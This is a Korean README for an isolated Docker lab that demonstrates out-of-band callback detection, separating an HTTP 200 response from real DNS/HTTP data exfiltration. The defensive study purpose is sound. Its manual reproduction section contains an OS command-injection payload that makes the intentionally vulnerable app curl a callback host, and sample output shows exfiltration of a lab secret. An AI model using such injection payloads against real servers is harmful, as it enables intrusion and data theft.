# OOB 콜백 공격 재현 랩 (격리 환경)

**목적**: 웹서버의 HTTP 응답이 `200`일 때, 그것이 *단순히 서버가 응답한 것*인지
*실제로 정보를 외부로 전송(OOB 콜백)한 것*인지를 **격리된 자기 랩 안에서** 재현·검증한다.

## 빠른 시작 (clone 후)

WSL2 Ubuntu에서 Docker Desktop(WSL2 엔진) 설치 후:

```bash
git clone https://github.com/dogs789/oob-lab.git
cd oob-lab
docker compose up -d --build        # 최초 빌드 몇 분 소요
docker compose exec attacker python verify.py
```

> 비공개 리포이므로 clone 시 GitHub 인증이 필요합니다. WSL2에서 `gh auth login`으로
> 한 번 로그인하거나, 자격증명 없이 받고 싶으면 리포 Settings에서 public으로 바꾸면 됩니다.

---

> 🔒 **범위/안전**: 모든 트래픽은 `internal: true`로 설정된 Docker 네트워크 안에만 머문다.
> 컨테이너에는 인터넷 경로가 없으므로 모든 DNS/HTTP 콜백은 랩 내부 리스너로만 향한다.
> **외부 실시스템은 절대 대상이 되지 않는다.** 취약 앱(`vuln-app`)은 의도적으로 취약하게
> 만든 실습용이며 격리 랩 밖에서 실행하면 안 된다.

---

## 핵심 개념: 프런트 채널과 백 채널의 분리

```
                 ┌───────┐        ┌────────────┐        ┌──────────────┐
  공격자  ──①──▶ │  WAF  │ ──②──▶ │  웹서버    │        │              │
 (attacker)      │ModSec │        │ (vuln-app) │ ──③──▶ │ OOB 리스너    │
                 │  CRS  │ ◀──────│  200 응답   │        │ DNS+HTTP 로거 │
                 └───────┘        └──────┬─────┘        └──────────────┘
                                         │  tcpdump (egress ground truth)
                                         ▼  = capture 컨테이너
```

- **① WAF**: 차단(403/406) 했는가, 통과시켰는가
- **② 웹서버**: 요청을 받아 몇으로 응답했는가 (여기서 `200`이 나옴)
- **③ Egress (결정적)**: 콜백이 실제로 나갔는가, **무엇을** 싣고 나갔는가

> **200은 ②의 사실일 뿐 ③을 증명하지 못한다.** benign 요청과 성공적 데이터 반출은
> 프런트 채널에서 완전히 동일한 `200`으로 보인다. 둘을 구분하는 것은 오직 **OOB 리스너
> 히트(백 채널) + 패킷 캡처**다.

---

## 구성 요소

| 서비스 | 역할 | 이미지/빌드 |
|---|---|---|
| `oob-listener` | 자체 DNS(53)+HTTP(80) 콜백 수신·로깅, base32/64 exfil 디코드, 조회 API(8081) | `oob-listener/` |
| `web` | 의도적 취약 웹서버 (`/ping?host=` → OS 커맨드 인젝션) | `vuln-app/` |
| `waf` | ModSecurity + OWASP CRS 리버스 프록시 | `owasp/modsecurity-crs:nginx` |
| `attacker` | 공격 트래픽 생성 + 검증기(`verify.py`) | `attacker/` |
| `capture` | 웹서버 netns에서 tcpdump → egress ground truth (`_data/egress.pcap`) | `capture/` |

고정 IP: 리스너 `172.28.0.10`, WAF `172.28.0.20`, web `172.28.0.30`, attacker `172.28.0.40`.
`web`의 DNS 리졸버는 리스너로 지정되어 `*.oob.lab`이 전부 랩 내부에서 해석된다.

---

## 요구 사양 / 설치 (Windows · i5-10400F · 16GB · WSL2 + Docker)

GPU(1660S)는 사용하지 않는다. 메모리 사용량은 합계 ~8GB 이내로 여유 있음.

1. **WSL2 설치** (PowerShell 관리자):
   ```powershell
   wsl --install
   ```
2. **Docker Desktop 설치** 후 Settings → General에서 *Use WSL 2 based engine* 체크,
   Resources에서 Memory를 6–8GB 정도로 두면 충분.
3. WSL2 Ubuntu 셸에서 이 폴더로 이동(또는 복사) 후 아래를 실행.

> Docker Desktop 없이 쓰려면 WSL2 Ubuntu 안에 docker 엔진을 직접 설치해도 된다.

---

## 실행

```bash
cd oob-lab
docker compose up -d --build        # 최초 빌드는 몇 분 소요
docker compose ps                   # 모든 서비스 up 확인
```

검증 실행:

```bash
docker compose exec attacker python verify.py
```

리스너 로그(실시간 콜백) / egress 캡처를 별도 창에서 보려면:

```bash
docker compose logs -f oob-listener     # DNS/HTTP 콜백이 들어오는 즉시 출력
docker compose logs -f capture          # 웹서버에서 리스너로 나가는 실제 패킷
```

정리:

```bash
docker compose down -v
```

---

## 예상 결과 (검증기 출력)

`verify.py`는 5개 케이스를 비교한다. 핵심은 **1번 baseline과 4·5번 exfil이 프런트에서
똑같이 200**이라는 점이다.

```
[✓] Control: benign ping (baseline)
    front     : status=200  waf=passed
    back(OOB) : 0 hit(s)
    => 200 but NO callback - server merely responded          ← 정보 전송 없음

[✓] DNS callback (proves outbound DNS occurred)
    back(OOB) : 1 hit(s)
    => OOB CALLBACK CONFIRMED - data left the host            ← DNS 콜백 발생

[✓] HTTP callback (proves outbound HTTP occurred)
    => OOB CALLBACK CONFIRMED - data left the host

[✓] DNS data exfiltration
    => OOB CALLBACK CONFIRMED  exfil='LAB-SECRET-7f3a9c21-EXFIL-ME'   ← 무엇이 나갔는지까지 증명

[✓] HTTP data exfiltration
    => OOB CALLBACK CONFIRMED  exfil='LAB-SECRET-7f3a9c21-EXFIL-ME'
```

- WAF `MODSEC_RULE_ENGINE: On`이면 일부 페이로드는 `waf=BLOCKED (403)`로 바뀐다.
  → 공격이 **앱에 도달하기 전에 WAF에서 끊겼음**을 뜻하며, 그때는 OOB 히트도 없다.
- `DetectionOnly`로 바꾸면 WAF가 로깅만 하고 통과시켜, 탐지는 되지만 OOB가 실제 발생하는
  상황을 관찰할 수 있다. 기본값은 `On`(차단)이며 환경변수로 토글한다:

  ```bash
  # 차단 모드 (기본): 공격이 WAF에서 403
  docker compose up -d --force-recreate waf

  # 탐지 전용 모드: 공격이 앱까지 통과 -> 프런트 200 + OOB 히트가 보인다
  MODSEC_RULE_ENGINE=DetectionOnly docker compose up -d --force-recreate waf
  docker compose exec attacker python verify.py
  ```

### 판정 규칙 요약
| 프런트 | OOB 히트 | 결론 |
|---|---|---|
| 200 | 없음 | 서버가 응답만 함. **외부 전송 없음** |
| 200 | 있음 | **외부 콜백 발생. 데이터가 호스트를 떠남** (exfil 디코드로 내용 확인) |
| 403/406 | 없음 | WAF 차단. 앱에 도달하지 못함 |

---

## 수동 재현 (검증기 없이)

```bash
# 리스너 조회 API 초기화
curl -s http://localhost:8081/reset

# WAF를 통해 OS 커맨드 인젝션으로 HTTP 콜백 유발
curl -s "http://localhost:8080/ping?host=127.0.0.1%3B%20curl%20http%3A%2F%2Fcanary.oob.lab%2F"

# 콜백이 실제로 들어왔는지 확인
curl -s "http://localhost:8081/hits?token=canary" | python -m json.tool
```

---

## 확장 옵션 (실 운영의 IPS/DDoS/미러링 대응)

- **IPS 시뮬레이션**: `capture` 지점에 **Suricata**를 인라인(AF_PACKET IPS 모드)으로
  붙이면 탐지→차단까지 재현 가능. ET Open 룰셋 + 커스텀 OOB 콜백 룰(예: 특정 DNS 쿼리
  패턴) 작성. 요청 시 compose 프로파일로 추가해 드릴 수 있음.
- **StreamForwarder / 트래픽 미러링**: 실트래픽을 실서버로 보내면서 동일 복사본을 분석
  싱크로 tee 하려면 **GoReplay(`gor`)** 를 WAF 앞단에 두는 구성이 가장 근접. 이것도 프로파일로
  추가 가능.
- **DDoS 대응장비**: 이 규모(단일 PC, 16GB)에서는 실제 anti-DDoS 어플라이언스 동작을
  의미 있게 재현할 수 없음 *(가정/한계 명시)*. rate 기반 탐지 룰(Suricata threshold,
  nginx `limit_req`) 수준의 모사까지가 현실적.

---

## 파일 구조
```
oob-lab/
├─ docker-compose.yml       # 격리 네트워크(internal) + 서비스 정의
├─ oob-listener/            # 자체 DNS+HTTP 콜백 리스너 (조회 API 포함)
├─ vuln-app/                # 의도적 취약 웹서버 (OS 커맨드 인젝션)
├─ attacker/verify.py       # 200 vs 실제 전송 판정 검증기
├─ capture/                 # egress ground-truth tcpdump
└─ _data/                   # 콜백 로그(hits.jsonl) + egress.pcap (실행 시 생성)
```
